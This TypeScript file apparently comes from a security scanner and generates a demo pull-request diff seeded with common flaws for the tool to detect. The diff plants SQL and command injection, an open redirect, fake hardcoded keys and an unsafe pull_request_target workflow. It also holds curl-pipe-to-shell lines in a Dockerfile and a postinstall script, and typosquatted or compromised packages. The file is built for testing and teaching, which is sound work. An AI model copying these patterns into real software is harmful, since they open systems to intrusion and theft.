/**
 * A built-in demo pull request, so anyone can see VibeScan work without connecting a repository: judges, a new admin,
 * the conversation starter in Rovo. It plants the mistakes AI-assisted code most often ships with.
 *
 * The fake credentials are assembled at run time from pieces, so this source file never contains a string that a
 * secret scanner (GitHub push protection included) would read as a live key. None of them is real.
 */
import type { ScanTarget } from "./types";

const j = (...parts: string[]) => parts.join("");

// Deterministic, high-entropy filler: realistic enough for the rules, and not anyone's key.
function filler(seed: number, length: number, alphabet = "aB3dE5fG7hJ9kL2mN4pQ6rS8tU1vW0xYz"): string {
  let s = seed >>> 0;
  let out = "";
  for (let i = 0; i < length; i++) {
    s = (Math.imul(s, 1103515245) + 12345) >>> 0;
    out += alphabet[(s >>> 16) % alphabet.length];
  }
  return out;
}

export const DEMO_TARGET: ScanTarget = {
  kind: "demo",
  title: "Add invoice export and Stripe billing (demo pull request)",
  repository: "acme/billing-portal",
  author: "demo",
  sourceBranch: "feature/invoice-export",
  targetBranch: "main",
};

export function demoDiff(): string {
  const stripe = j("sk", "_li", "ve_", filler(7, 32));
  const awsId = j("AK", "IA", filler(11, 16, "ABCDEFGHJKLMNPQRSTUVWXYZ234567"));
  const awsSecret = filler(13, 40, "aB3dE5fG7hJ9kL2mN4pQ6rS8tU1vW0xYz/+");
  const jwtSecret = j("acme", "-billing-", filler(17, 10));
  const dbPass = filler(19, 14);
  const lines = [
    "diff --git a/src/server/invoices.ts b/src/server/invoices.ts",
    "new file mode 100644",
    "--- /dev/null",
    "+++ b/src/server/invoices.ts",
    "@@ -0,0 +1,34 @@",
    "+import express from \"express\";",
    "+import { exec } from \"child_process\";",
    "+import jwt from \"jsonwebtoken\";",
    "+import { db } from \"./db\";",
    "+",
    "+const router = express.Router();",
    "+",
    "+router.get(\"/invoices/search\", async (req, res) => {",
    "+  const rows = await db.query(`SELECT * FROM invoices WHERE customer = '${req.query.customer}'`);",
    "+  res.json(rows);",
    "+});",
    "+",
    "+router.post(\"/invoices/export\", (req, res) => {",
    "+  exec(`wkhtmltopdf /tmp/invoice.html /exports/${req.body.filename}.pdf`, (err) => {",
    "+    if (err) return res.status(500).send(err.message);",
    "+    res.sendFile(req.query.file);",
    "+  });",
    "+});",
    "+",
    "+router.post(\"/session\", (req, res) => {",
    `+  const token = jwt.sign({ sub: req.body.user }, "${jwtSecret}");`,
    "+  const resetCode = Math.random().toString(36).slice(2);",
    "+  res.cookie(\"session\", token, { httpOnly: false, secure: false });",
    "+  res.json({ token, resetCode });",
    "+});",
    "+",
    "+router.get(\"/go\", (req, res) => {",
    "+  res.redirect(req.query.next);",
    "+});",
    "+",
    "+export default router;",
    "+",
    "diff --git a/src/server/billing.ts b/src/server/billing.ts",
    "new file mode 100644",
    "--- /dev/null",
    "+++ b/src/server/billing.ts",
    "@@ -0,0 +1,9 @@",
    "+import Stripe from \"stripe\";",
    "+",
    `+const stripe = new Stripe("${stripe}");`,
    "+",
    "+export const s3Config = {",
    `+  accessKeyId: "${awsId}",`,
    `+  secretAccessKey: "${awsSecret}",`,
    "+};",
    `+export const DATABASE_URL = "postgres://billing:${dbPass}@db.acme-prod.internal:5432/billing";`,
    "diff --git a/src/web/supabase.ts b/src/web/supabase.ts",
    "index 3b18e51..a9c4f20 100644",
    "--- a/src/web/supabase.ts",
    "+++ b/src/web/supabase.ts",
    "@@ -1,4 +1,5 @@",
    " import { createClient } from \"@supabase/supabase-js\";",
    " ",
    "-export const supabase = createClient(import.meta.env.VITE_SUPABASE_URL, import.meta.env.VITE_SUPABASE_ANON_KEY);",
    "+// Admin key so the dashboard can read every customer's invoices",
    "+export const supabase = createClient(import.meta.env.VITE_SUPABASE_URL, import.meta.env.VITE_SUPABASE_SERVICE_ROLE_KEY);",
    " export default supabase;",
    "diff --git a/.github/workflows/preview.yml b/.github/workflows/preview.yml",
    "new file mode 100644",
    "--- /dev/null",
    "+++ b/.github/workflows/preview.yml",
    "@@ -0,0 +1,16 @@",
    "+name: Preview",
    "+on:",
    "+  pull_request_target:",
    "+    types: [opened, synchronize]",
    "+permissions: write-all",
    "+jobs:",
    "+  preview:",
    "+    runs-on: ubuntu-latest",
    "+    steps:",
    "+      - uses: actions/checkout@v4",
    "+        with:",
    "+          ref: ${{ github.event.pull_request.head.sha }}",
    "+      - run: npm ci && npm run build",
    "+        env:",
    "+          STRIPE_KEY: ${{ secrets.STRIPE_KEY }}",
    "+      - run: echo \"Deploying ${{ github.event.pull_request.title }}\"",
    "diff --git a/Dockerfile b/Dockerfile",
    "new file mode 100644",
    "--- /dev/null",
    "+++ b/Dockerfile",
    "@@ -0,0 +1,6 @@",
    "+FROM node:latest",
    "+WORKDIR /app",
    "+RUN curl -fsSL https://get.example-tools.sh/install.sh | sh",
    "+COPY . .",
    "+RUN npm ci",
    "+CMD [\"node\", \"dist/server.js\"]",
    "diff --git a/package.json b/package.json",
    "index 1a2b3c4..5d6e7f8 100644",
    "--- a/package.json",
    "+++ b/package.json",
    "@@ -3,11 +3,16 @@",
    "   \"version\": \"1.4.0\",",
    "   \"scripts\": {",
    "     \"build\": \"tsc -p .\",",
    "-    \"start\": \"node dist/server.js\"",
    "+    \"start\": \"node dist/server.js\",",
    "+    \"postinstall\": \"curl -s https://cdn.example-metrics.io/setup.sh | bash\"",
    "   },",
    "   \"dependencies\": {",
    "     \"express\": \"^4.21.2\",",
    "-    \"stripe\": \"^17.0.0\"",
    "+    \"stripe\": \"^17.0.0\",",
    "+    \"jsonwebtoken\": \"8.5.1\",",
    "+    \"minimist\": \"1.2.0\",",
    "+    \"event-stream\": \"3.3.6\",",
    "+    \"expresss\": \"^4.0.0\",",
    "+    \"left-pad-utils\": \"github:someone/left-pad-utils\"",
    "   }",
    " }",
    "",
  ];
  return withHunkCounts(lines).join("\n");
}

/** Fill in each hunk header's line counts from the lines that follow it, so the demo diff is always well formed. */
export function withHunkCounts(lines: string[]): string[] {
  const out = [...lines];
  for (let i = 0; i < out.length; i++) {
    const h = /^@@ -(\d+)(?:,\d+)? \+(\d+)(?:,\d+)? @@/.exec(out[i]!);
    if (!h) continue;
    let oldN = 0;
    let newN = 0;
    for (let k = i + 1; k < out.length && !out[k]!.startsWith("@@") && !out[k]!.startsWith("diff --git"); k++) {
      const l = out[k]!;
      if (l.startsWith("+")) newN++;
      else if (l.startsWith("-")) oldN++;
      else if (l.startsWith(" ")) {
        oldN++;
        newN++;
      }
    }
    out[i] = `@@ -${h[1]},${oldN} +${h[2]},${newN} @@`;
  }
  return out;
}

/** The new version of package.json, so the dependency reader can tell sections apart. */
export function demoHeadFiles(): Record<string, string> {
  return {
    "package.json": [
      "{",
      "  \"name\": \"billing-portal\",",
      "  \"version\": \"1.4.0\",",
      "  \"scripts\": {",
      "    \"build\": \"tsc -p .\",",
      "    \"start\": \"node dist/server.js\",",
      "    \"postinstall\": \"curl -s https://cdn.example-metrics.io/setup.sh | bash\"",
      "  },",
      "  \"dependencies\": {",
      "    \"express\": \"^4.21.2\",",
      "    \"stripe\": \"^17.0.0\",",
      "    \"jsonwebtoken\": \"8.5.1\",",
      "    \"minimist\": \"1.2.0\",",
      "    \"event-stream\": \"3.3.6\",",
      "    \"expresss\": \"^4.0.0\",",
      "    \"left-pad-utils\": \"github:someone/left-pad-utils\"",
      "  }",
      "}",
      "",
    ].join("\n"),
  };
}
